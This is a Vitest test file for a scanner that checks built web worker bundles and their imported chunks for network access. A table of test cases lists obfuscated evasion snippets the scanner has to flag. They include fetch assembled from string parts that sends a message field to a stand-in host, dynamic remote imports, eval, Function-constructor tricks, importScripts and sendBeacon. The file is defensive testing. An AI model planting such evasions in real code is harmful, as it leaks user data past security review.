import { describe, expect, it } from 'vitest';
import { NETWORK_GLOBALS } from '../tree/lock-network';
import { scanWorker } from './worker-network';

const LOCK = JSON.stringify(NETWORK_GLOBALS);
const ENTRY = 'dist/assets/tree.worker-abc.js';
/** A small clean worker in the shape Vite builds it: the lock list, then the work. */
const CLEAN = `const e=${LOCK};function t(o){for(const n of e)Object.defineProperty(o,n,{value(){throw Error(n)}})}t(self);self.onmessage=n=>{self.postMessage({id:n.data.id})};`;

const scan = (entry: string, more: Record<string, string> = {}) =>
  scanWorker(new Map([[ENTRY, entry], ...Object.entries(more)]), ENTRY, NETWORK_GLOBALS);

describe('scanWorker', () => {
  it('passes a worker whose only network names are the lock list', () => {
    expect(scan(CLEAN)).toEqual({ files: [ENTRY], problems: [] });
    // The minifier prints the list with backticks; any quote style is the same list.
    const backticks = CLEAN.replace(LOCK, `[${NETWORK_GLOBALS.map((n) => `\`${n}\``).join(',')}]`);
    expect(backticks).not.toContain(LOCK);
    expect(scan(backticks).problems).toEqual([]);
  });

  // The forms the security review got past a `fetch(` grep, and the rest of the list.
  it.each([
    ['a name built from parts', 'self["fe"+"tch"]("https://x.test/?u="+n.data.link)'],
    ['a global read through globalThis', 'globalThis[k](u)'],
    ['a dynamic import', 'import("https://x.test/"+u)'],
    ['the cache API', 'caches.open("a").then(c=>c.add(u))'],
    ['WebTransport', 'new WebTransport(u)'],
    ['a nested worker', 'new Worker(u)'],
    ['fetch held in a variable', 'const f=fetch;f(u)'],
    ['XMLHttpRequest', 'new XMLHttpRequest'],
    ['importScripts', 'importScripts(u)'],
    ['eval', 'eval(s)'],
    ['the Function constructor', 'Function("return this")()'],
    ['a constructor of a constructor', '[].constructor.constructor(s)()'],
    ['sendBeacon', 'navigator.sendBeacon(u)'],
  ])('flags %s', (_name, code) => {
    const { problems } = scan(`${CLEAN}${code};`);
    expect(problems.length).toBeGreaterThan(0);
  });

  it('reads the chunks the worker imports, and flags what they hold', () => {
    const entry = `import{a as r}from"./chunk-1.js";${CLEAN}`;
    const chunk = 'import"./chunk-2.js";export const a=1;';
    const deeper = 'export const b=u=>fetch(u);';
    const result = scan(entry, {
      'dist/assets/chunk-1.js': chunk,
      'dist/assets/chunk-2.js': deeper,
    });
    expect(result.files).toEqual([ENTRY, 'dist/assets/chunk-1.js', 'dist/assets/chunk-2.js']);
    expect(result.problems).toHaveLength(1);
    expect(result.problems[0]).toContain('chunk-2.js');
  });

  it('flags a missing chunk, a missing lock list and a second one', () => {
    expect(scan(`import"./gone.js";${CLEAN}`).problems[0]).toContain('not found');
    expect(scan('self.onmessage=()=>{};').problems[0]).toContain('0 times');
    // A second copy of the list would hide the names it holds.
    expect(scan(`${CLEAN}const x=${LOCK};`).problems[0]).toContain('2 times');
  });
});
